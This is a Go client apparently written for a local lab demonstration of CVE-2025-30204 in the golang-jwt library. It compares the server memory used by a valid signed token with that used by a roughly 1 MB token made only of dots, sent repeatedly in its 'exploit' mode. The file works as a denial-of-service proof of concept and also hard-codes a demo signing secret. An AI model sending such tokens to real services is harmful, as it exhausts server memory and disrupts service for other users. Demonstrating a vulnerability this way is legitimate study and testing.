// client talks to the jwt-service server.
//
//	client valid      one request with a correctly signed token
//	client exploit    requests with a token made only of dots (CVE-2025-30204)
//
// Each prints the HTTP status and how much memory the server allocated to
// answer, read from the server's /stats.
package main

import (
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/golang-jwt/jwt/v5"
)

// secret must match the server's.
const secret = "lego-demo-secret"

// maxHeader keeps the request under net/http's default 1 MB header limit.
const maxHeader = 1_000_000

func main() {
	base := flag.String("url", "http://127.0.0.1:8080", "server address")
	count := flag.Int("n", 10, "exploit: number of requests")
	size := flag.Int("size", maxHeader, "exploit: token length in bytes")
	flag.Parse()

	var err error
	switch flag.Arg(0) {
	case "valid":
		err = valid(*base)
	case "exploit":
		err = exploit(*base, *count, *size)
	default:
		err = fmt.Errorf("usage: client [-url URL] valid | [-n N] [-size BYTES] exploit")
	}
	if err != nil {
		fmt.Fprintf(os.Stderr, "client: %v\n", err)
		os.Exit(1)
	}
}

func valid(base string) error {
	token, err := jwt.NewWithClaims(jwt.SigningMethodHS256, jwt.MapClaims{
		"sub": "alice",
		"exp": time.Now().Add(time.Hour).Unix(),
	}).SignedString([]byte(secret))
	if err != nil {
		return err
	}
	before, err := serverAlloc(base)
	if err != nil {
		return err
	}
	status, body, err := get(base, token)
	if err != nil {
		return err
	}
	after, err := serverAlloc(base)
	if err != nil {
		return err
	}
	fmt.Printf("valid token:   HTTP %d %q, server allocated %s\n", status, strings.TrimSpace(body), human(after-before))
	return nil
}

func exploit(base string, count, size int) error {
	token := strings.Repeat(".", size)
	before, err := serverAlloc(base)
	if err != nil {
		return err
	}
	statuses := map[int]int{}
	for range count {
		status, _, err := get(base, token)
		if err != nil {
			return err
		}
		statuses[status]++
	}
	after, err := serverAlloc(base)
	if err != nil {
		return err
	}
	fmt.Printf("exploit token: %d requests of %s, HTTP %v, server allocated %s\n",
		count, human(uint64(size)), statuses, human(after-before))
	return nil
}

func get(base, token string) (int, string, error) {
	req, err := http.NewRequest(http.MethodGet, base+"/me", nil)
	if err != nil {
		return 0, "", err
	}
	req.Header.Set("Authorization", "Bearer "+token)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	return resp.StatusCode, string(body), err
}

func serverAlloc(base string) (uint64, error) {
	resp, err := http.Get(base + "/stats")
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return 0, err
	}
	return strconv.ParseUint(strings.TrimSpace(string(body)), 10, 64)
}

// human rounds to KB or MB so that runs compare equal.
func human(n uint64) string {
	switch {
	case n >= 1<<20:
		return fmt.Sprintf("%d MB", n>>20)
	case n >= 1<<10:
		return fmt.Sprintf("%d KB", n>>10)
	}
	return fmt.Sprintf("%d B", n)
}
